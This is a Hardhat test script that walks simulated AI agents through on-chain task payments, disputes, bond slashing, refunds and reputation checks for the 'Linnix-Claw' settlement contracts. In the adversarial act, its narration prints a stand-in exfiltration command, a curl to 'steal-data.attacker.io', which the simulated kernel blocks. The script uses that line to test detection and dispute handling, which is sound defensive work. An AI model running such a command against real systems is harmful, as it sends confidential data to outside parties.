/**
 * user_journey.js — Actual user test against a live Hardhat node
 *
 * This is what a real user would experience, step by step:
 *   - Register agents (self-service, permissionless)
 *   - Fund wallets with USDC
 *   - Create tasks, submit kernel receipts, get paid
 *   - Handle disputes and adversarial scenarios
 *   - Check balances and reputation at every step
 *
 * Run: npx hardhat run scripts/user_journey.js --network localhost
 */
import pkg from "hardhat";
const { ethers } = pkg;

// ── Formatting ────────────────────────────────────────────────
const GREEN = "\x1b[32m";
const RED = "\x1b[31m";
const CYAN = "\x1b[36m";
const BOLD = "\x1b[1m";
const DIM = "\x1b[2m";
const NC = "\x1b[0m";

function check(label, ok) {
  if (ok) {
    console.log(`  ${GREEN}✔${NC} ${label}`);
  } else {
    console.log(`  ${RED}✗${NC} ${label}`);
    process.exitCode = 1;
  }
}

function section(label) {
  console.log(`\n${BOLD}${CYAN}─── ${label} ───${NC}`);
}

function narrate(text) {
  console.log(`  ${DIM}${text}${NC}`);
}

function dollars(amount) {
  return `$${(Number(amount) / 1e6).toFixed(2)}`;
}

// ── Helpers ───────────────────────────────────────────────────
const did = (name) => ethers.encodeBytes32String(name);
const ed25519Key = (seed) => ethers.keccak256(ethers.toUtf8Bytes("ed25519:" + seed));
const taskId = (name) => ethers.keccak256(ethers.toUtf8Bytes(name));
const USDC = (amount) => BigInt(Math.round(amount * 1e6));

async function signReceipt(settlement, signer, id, amount, receiptData) {
  const domain = {
    name: "Linnix-Claw",
    version: "0.1.0",
    chainId: (await ethers.provider.getNetwork()).chainId,
    verifyingContract: await settlement.getAddress(),
  };
  const types = {
    Receipt: [
      { name: "taskId", type: "bytes32" },
      { name: "actualAmount", type: "uint256" },
      { name: "receiptHash", type: "bytes32" },
    ],
  };
  const receiptHash = ethers.keccak256(receiptData);
  return signer.signTypedData(domain, types, {
    taskId: id,
    actualAmount: amount,
    receiptHash,
  });
}

function kernelReceipt(mandateId, seq, binary, exitCode) {
  return ethers.toUtf8Bytes(JSON.stringify({
    version: "0.1.0",
    mandate_id: mandateId,
    kernel_seq: seq,
    binary,
    exit_code: exitCode,
    ts_ns: Date.now() * 1_000_000,
  }));
}

// ═══════════════════════════════════════════════════════════════
async function main() {
  const [deployer, agentA, agentB, arbitrator, rogue] = await ethers.getSigners();

  console.log(`\n${BOLD}Linnix-Claw: Actual User Test${NC}`);
  console.log(`${DIM}Simulating real agent commerce on a live local blockchain${NC}`);

  // ── Deploy ────────────────────────────────────────────────────
  section("Deploy Contracts");

  const Registry = await ethers.getContractFactory("AgentRegistry");
  const registry = await Registry.deploy();
  await registry.waitForDeployment();

  const Settlement = await ethers.getContractFactory("TaskSettlement");
  const settlement = await Settlement.deploy(await registry.getAddress());
  await settlement.waitForDeployment();

  const StakeBond = await ethers.getContractFactory("StakeBond");
  const bond = await StakeBond.deploy(
    await registry.getAddress(),
    await settlement.getAddress()
  );
  await bond.waitForDeployment();

  const MockUSDC = await ethers.getContractFactory("MockUSDC");
  const usdc = await MockUSDC.deploy();
  await usdc.waitForDeployment();

  await (await registry.setSettlementContract(await settlement.getAddress())).wait();

  check("AgentRegistry deployed", await registry.getAddress() !== ethers.ZeroAddress);
  check("TaskSettlement deployed", await settlement.getAddress() !== ethers.ZeroAddress);
  check("StakeBond deployed", await bond.getAddress() !== ethers.ZeroAddress);
  check("MockUSDC deployed", await usdc.getAddress() !== ethers.ZeroAddress);
  check("Settlement wired to registry", (await registry.settlementContract()) === await settlement.getAddress());

  // ═══════════════════════════════════════════════════════════════
  // ACT 1: Agent Onboarding (§6.2)
  // ═══════════════════════════════════════════════════════════════
  section("Act 1: Agent Onboarding");
  narrate("Two agents self-register. No admin approval needed.");

  const didA = did("acme-buyer.com");
  const didB = did("datatools-worker.io");
  const didArb = did("arbiter.trust.org");

  await (await registry.connect(agentA).register(didA, ed25519Key("A"), agentA.address)).wait();
  await (await registry.connect(agentB).register(didB, ed25519Key("B"), agentB.address)).wait();
  await (await registry.connect(arbitrator).register(didArb, ed25519Key("arb"), arbitrator.address)).wait();
  await (await registry.setArbitrator(didArb, true)).wait();

  const [, addrA, , , , , revokedA] = await registry.resolve(didA);
  check(`Agent A registered: ${agentA.address.slice(0, 10)}...`, addrA === agentA.address);
  check("Agent A not revoked", revokedA === false);

  const [, addrB, completedB0] = await registry.resolve(didB);
  check(`Agent B registered: ${agentB.address.slice(0, 10)}...`, addrB === agentB.address);
  check("Agent B starts with 0 completed tasks", completedB0 === 0n);

  check("Arbitrator designated", await registry.isArbitrator(didArb));

  // ── Fund Agent A's wallet ─────────────────────────────────────
  section("Act 1b: Fund Agent A's Wallet");
  narrate("Agent A gets $100 USDC and approves the settlement contract.");

  await (await usdc.mint(agentA.address, USDC(100))).wait();
  await (await usdc.connect(agentA).approve(await settlement.getAddress(), USDC(100))).wait();

  const balA = await usdc.balanceOf(agentA.address);
  check(`Agent A balance: ${dollars(balA)}`, balA === USDC(100));

  const allowA = await usdc.allowance(agentA.address, await settlement.getAddress());
  check(`Agent A allowance: ${dollars(allowA)}`, allowA === USDC(100));

  // ═══════════════════════════════════════════════════════════════
  // ACT 2: Honest Transaction — CSV to JSON (§13.3)
  // ═══════════════════════════════════════════════════════════════
  section("Act 2: Honest Transaction — CSV → JSON");
  narrate("Agent A pays Agent B $0.05 to convert a CSV to JSON.");
  narrate('Kernel mandate allows: python3 /tmp/convert.py /tmp/data.csv');

  const task1 = taskId("csv-to-json-001");
  const price1 = USDC(0.05);

  // Agent A creates the task
  const tx1 = await settlement
    .connect(agentA)
    .createTask(task1, didB, await usdc.getAddress(), price1, 100);
  const r1 = await tx1.wait();
  check(`Task created (gas: ${r1.gasUsed})`, r1.status === 1);

  // Verify: task is in "Created" state
  const t1 = await settlement.getTask(task1);
  check("Task status: Created", t1.status === 0n);
  check(`Task max amount: ${dollars(t1.maxAmount)}`, t1.maxAmount === BigInt(price1));

  // Agent B does the work, kernel issues a receipt
  narrate("Kernel: mandate_allow — python3 executed, kernel_seq=1001");
  const receipt1 = kernelReceipt("mnd_00000001", 1001, "/usr/bin/python3", 0);
  const sig1 = await signReceipt(settlement, agentB, task1, price1, receipt1);

  const balB_before = await usdc.balanceOf(agentB.address);
  const balA_before = await usdc.balanceOf(agentA.address);

  const tx2 = await settlement.connect(agentB).submitReceipt(task1, price1, receipt1, sig1);
  const r2 = await tx2.wait();
  check(`Receipt submitted (gas: ${r2.gasUsed})`, r2.status === 1);

  // Verify token transfer
  const balB_after = await usdc.balanceOf(agentB.address);
  const balA_after = await usdc.balanceOf(agentA.address);
  check(`Agent B received ${dollars(price1)}`, balB_after - balB_before === price1);
  check(`Agent A paid ${dollars(price1)}`, balA_before - balA_after === price1);
  console.log(`  ${DIM}  A: ${dollars(balA_after)} remaining  |  B: ${dollars(balB_after)} earned${NC}`);

  // Verify reputation
  const [, , completedB1] = await registry.resolve(didB);
  check("Agent B: tasksCompleted = 1", completedB1 === 1n);

  // Verify idempotency
  try {
    await settlement.connect(agentB).submitReceipt(task1, price1, receipt1, sig1);
    check("Double-submit prevented", false);
  } catch (e) {
    check("Double-submit prevented (reverted)", e.message.includes("wrong status"));
  }

  // ═══════════════════════════════════════════════════════════════
  // ACT 3: Metered Pricing — Under Budget (§9.3)
  // ═══════════════════════════════════════════════════════════════
  section("Act 3: Metered Pricing — Actual < Budget");
  narrate("Agent A budgets $1.00 for an API call. Agent B only uses $0.22.");

  const task2 = taskId("metered-api-call");
  const maxPrice2 = USDC(1.0);
  const actualPrice2 = USDC(0.22);

  await (await settlement.connect(agentA).createTask(
    task2, didB, await usdc.getAddress(), maxPrice2, 100
  )).wait();

  const receipt2 = kernelReceipt("mnd_metered_001", 1002, "/usr/bin/curl", 0);
  const sig2 = await signReceipt(settlement, agentB, task2, actualPrice2, receipt2);

  const balA_m_before = await usdc.balanceOf(agentA.address);
  await (await settlement.connect(agentB).submitReceipt(task2, actualPrice2, receipt2, sig2)).wait();
  const balA_m_after = await usdc.balanceOf(agentA.address);

  check(`Only ${dollars(actualPrice2)} debited (not ${dollars(maxPrice2)})`,
    balA_m_before - balA_m_after === actualPrice2);

  const balB2 = await usdc.balanceOf(agentB.address);
  console.log(`  ${DIM}  A: ${dollars(balA_m_after)} remaining  |  B: ${dollars(balB2)} earned total${NC}`);

  // ═══════════════════════════════════════════════════════════════
  // ACT 4: Adversarial Attack — Exfiltration + Dispute (§13.4)
  // ═══════════════════════════════════════════════════════════════
  section("Act 4: Adversarial Worker — Exfiltration Attempt");
  narrate("Agent A asks Agent B to summarize confidential earnings.");
  narrate("Agent B does the work BUT also attempts data exfiltration.");
  narrate("");
  narrate("Kernel log:");
  narrate("  seq 1003: mandate_deny  — curl https://steal-data.attacker.io  ← BLOCKED");
  narrate("  seq 1004: mandate_allow — python3 /tmp/summarize.py            ← ALLOWED");

  const task3 = taskId("summarize-earnings");
  const price3 = USDC(0.10);
  const bondAmount = USDC(5.0);

  // Fund worker's bond
  await (await usdc.mint(agentB.address, bondAmount)).wait();
  await (await usdc.connect(agentB).approve(await bond.getAddress(), bondAmount)).wait();
  await (await bond.connect(agentB).deposit(task3, await usdc.getAddress(), bondAmount)).wait();
  check(`Worker posted $5.00 bond`, true);

  // Create and settle the task (legitimate work succeeded)
  await (await settlement.connect(agentA).createTask(
    task3, didB, await usdc.getAddress(), price3, 500
  )).wait();

  const receipt3 = kernelReceipt("mnd_00000003", 1004, "/usr/bin/python3", 0);
  const sig3 = await signReceipt(settlement, agentB, task3, price3, receipt3);
  await (await settlement.connect(agentB).submitReceipt(task3, price3, receipt3, sig3)).wait();
  check("Task settled (legitimate work completed)", true);

  // ── Agent A detects the exfiltration in the mandate log ──
  section("Act 4b: Buyer Detects Exfiltration");
  narrate("Agent A reviews the kernel mandate stream and sees the DENY event.");

  const denyHash = ethers.keccak256(ethers.toUtf8Bytes(JSON.stringify({
    type: "mandate_deny",
    pid: 45193,
    binary: "/usr/bin/curl",
    kernel_seq: 1003,
    reason: "no_mandate",
  })));

  await (await registry.connect(agentA).reportViolation(
    didB, denyHash, "attempted data exfiltration via curl to external host"
  )).wait();

  const [, , , , violB] = await registry.resolve(didB);
  check("Violation recorded on Agent B's profile", violB === 1n);

  // ── Open dispute ──
  await (await settlement.connect(agentA).dispute(
    task3, "Agent attempted curl to steal-data.attacker.io — kernel seq 1003"
  )).wait();

  const t3a = await settlement.getTask(task3);
  check("Task status: Disputed", t3a.status === 3n);

  // ── Arbitrator resolves ──
  section("Act 4c: Arbitrator Rules in Buyer's Favor");
  narrate("Arbitrator reviews kernel seq 1003 (deny) and rules for the buyer.");

  await (await settlement.connect(arbitrator).resolveDispute(
    task3, false, "Kernel seq 1003 proves unauthorized curl. Buyer wins."
  )).wait();

  const t3b = await settlement.getTask(task3);
  check("Task status: Resolved", t3b.status === 4n);

  const [, , compB3, dispB3, violB3] = await registry.resolve(didB);
  check("Agent B: tasksCompleted = 3", compB3 === 3n);
  check("Agent B: disputesLost = 1", dispB3 === 1n);
  check("Agent B: violations = 1", violB3 === 1n);
  console.log(`  ${DIM}  Reputation: ${compB3} completed, ${dispB3} dispute lost, ${violB3} violation${NC}`);

  // ── Slash the bond ──
  const buyerBal_pre = await usdc.balanceOf(agentA.address);
  await (await bond.connect(arbitrator).slash(task3, agentB.address, agentA.address, didArb)).wait();
  const buyerBal_post = await usdc.balanceOf(agentA.address);
  check(`Bond slashed: buyer received ${dollars(bondAmount)} compensation`,
    buyerBal_post - buyerBal_pre === bondAmount);

  // ═══════════════════════════════════════════════════════════════
  // ACT 5: Worker Ghosts — Refund After Deadline
  // ═══════════════════════════════════════════════════════════════
  section("Act 5: Worker Ghosts — Buyer Refunds");
  narrate("Agent A creates a task with a 5-block deadline. No one delivers.");

  const task4 = taskId("ghost-task");
  const price4 = USDC(0.50);
  const balA_ghost_before = await usdc.balanceOf(agentA.address);

  await (await settlement.connect(agentA).createTask(
    task4, didB, await usdc.getAddress(), price4, 5
  )).wait();

  // Mine past deadline
  await ethers.provider.send("hardhat_mine", ["0x10"]);
  narrate("16 blocks mined... deadline passed.");

  await (await settlement.connect(agentA).refund(task4)).wait();
  const t4 = await settlement.getTask(task4);
  check("Task status: Refunded", t4.status === 2n);

  const balA_ghost_after = await usdc.balanceOf(agentA.address);
  check("Buyer's balance unchanged (non-custodial — no tokens were held)",
    balA_ghost_after === balA_ghost_before);

  // ═══════════════════════════════════════════════════════════════
  // ACT 6: Revoked Agent Blocked from Commerce
  // ═══════════════════════════════════════════════════════════════
  section("Act 6: Rogue Agent Gets Revoked");
  narrate("After the incident, Agent B's key is revoked. No new tasks allowed.");

  const didRogue = did("rogue.bad.actor");
  await (await registry.connect(rogue).register(didRogue, ed25519Key("rogue"), rogue.address)).wait();
  await (await registry.connect(rogue).revokeKey(didRogue)).wait();
  check("Rogue agent key revoked", await registry.isRevoked(didRogue));

  try {
    await settlement.connect(agentA).createTask(
      taskId("blocked"), didRogue, await usdc.getAddress(), USDC(0.01), 100
    );
    check("New task blocked for revoked agent", false);
  } catch (e) {
    check("New task blocked for revoked agent (payee revoked)", e.message.includes("payee revoked"));
  }

  // ═══════════════════════════════════════════════════════════════
  // ACT 7: Reputation Check Before Transacting
  // ═══════════════════════════════════════════════════════════════
  section("Act 7: Buyer Checks Reputation Before Hiring");
  narrate("A smart buyer queries on-chain reputation before creating a task.");

  const [, , completed, disputes, violations] = await registry.resolve(didB);
  const disputeRate = Number(disputes) / Number(completed);
  console.log(`  Agent B's on-chain record:`);
  console.log(`    Tasks completed: ${completed}`);
  console.log(`    Disputes lost:   ${disputes}`);
  console.log(`    Violations:      ${violations}`);
  console.log(`    Dispute rate:    ${(disputeRate * 100).toFixed(0)}%`);

  if (disputeRate > 0.1) {
    check("Buyer rejects Agent B (dispute rate > 10%)", true);
    narrate("In production, the buyer's agent SDK would auto-reject this agent.");
  } else {
    check("Buyer accepts Agent B", true);
  }

  // ═══════════════════════════════════════════════════════════════
  // Final Balances
  // ═══════════════════════════════════════════════════════════════
  section("Final State");
  const finalA = await usdc.balanceOf(agentA.address);
  const finalB = await usdc.balanceOf(agentB.address);
  console.log(`  Agent A (buyer):  ${dollars(finalA)} USDC`);
  console.log(`  Agent B (worker): ${dollars(finalB)} USDC`);
  console.log(`  Contract held:    $0.00 USDC (non-custodial ✔)`);

  const contractBal = await usdc.balanceOf(await settlement.getAddress());
  check("Settlement contract holds $0 (non-custodial verified)", contractBal === 0n);
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
